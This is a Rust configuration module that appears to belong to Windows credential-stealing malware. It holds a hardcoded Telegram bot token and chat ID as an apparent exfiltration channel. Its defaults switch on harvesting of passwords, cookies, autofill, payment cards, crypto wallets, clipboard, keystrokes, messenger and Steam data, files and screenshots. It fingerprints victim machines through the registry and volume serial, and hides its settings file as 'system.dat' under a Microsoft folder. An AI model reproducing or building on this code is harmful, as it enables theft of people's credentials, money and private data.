use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::path::PathBuf;

#[derive(Serialize, Deserialize, Clone, Debug)]
pub struct Config {
    pub bot_token: String,
    pub chat_id: i64,
    pub hwid: String,
    pub interval_min: u64,
    pub collect: CollectOpts,
}

#[derive(Serialize, Deserialize, Clone, Debug)]
pub struct CollectOpts {
    pub passwords: bool,
    pub cookies: bool,
    pub autofill: bool,
    pub history: bool,
    pub cards: bool,
    pub wallets: bool,
    pub clip: bool,
    pub keylog: bool,
    pub messengers: bool,
    pub steam: bool,
    pub files: bool,
    pub screenshot: bool,
}

impl Default for Config {
    fn default() -> Self {
        Self {
            bot_token: "9131807079:AAHWLPUiGMS7R7CpzykamBD8dYQUP6JjcBs".to_string(),
            chat_id: 8224529558,
            hwid: compute_hwid(),
            interval_min: 30,
            collect: CollectOpts {
                passwords: true,
                cookies: true,
                autofill: true,
                history: true,
                cards: true,
                wallets: true,
                clip: true,
                keylog: true,
                messengers: true,
                steam: true,
                files: true,
                screenshot: true,
            },
        }
    }
}

pub fn compute_hwid() -> String {
    let host = std::env::var("COMPUTERNAME").unwrap_or_default();
    let user = std::env::var("USERNAME").unwrap_or_default();
    let guid = machine_guid().unwrap_or_default();
    let vol = volume_serial().unwrap_or_default();
    let mut h = Sha256::new();
    h.update(host.as_bytes());
    h.update(user.as_bytes());
    h.update(guid.as_bytes());
    h.update(vol.as_bytes());
    hex::encode(&h.finalize()[..8])
}

fn machine_guid() -> Option<String> {
    let hklm = winreg::RegKey::predef(winreg::enums::HKEY_LOCAL_MACHINE);
    hklm.open_subkey("SOFTWARE\\Microsoft\\Cryptography")
        .ok()?
        .get_value("MachineGuid")
        .ok()
}

fn volume_serial() -> Option<String> {
    use windows::Win32::Storage::FileSystem::GetVolumeInformationW;
    use windows::core::HSTRING;
    let root = HSTRING::from("C:\\");
    let mut serial = 0u32;
    let mut max_len = 0u32;
    let mut flags = 0u32;
    let mut fs_name = [0u16; 32];
    unsafe {
        if GetVolumeInformationW(
            &root, None,
            Some(&mut serial),
            Some(&mut max_len),
            Some(&mut flags),
            Some(&mut fs_name),
        ).is_err() { return None; }
    }
    Some(format!("{:08X}", serial))
}

pub fn config_path() -> PathBuf {
    dirs::data_local_dir().unwrap_or_default()
        .join("Microsoft").join("Windows").join("system.dat")
}

pub fn load(path: &PathBuf) -> anyhow::Result<Config> {
    let s = std::fs::read_to_string(path)?;
    let c: Config = serde_json::from_str(&s)?;
    Ok(c)
}

pub fn save(path: &PathBuf, cfg: &Config) -> anyhow::Result<()> {
    let s = serde_json::to_string_pretty(cfg)?;
    std::fs::create_dir_all(path.parent().unwrap()).ok();
    std::fs::write(path, s)?;
    Ok(())
}
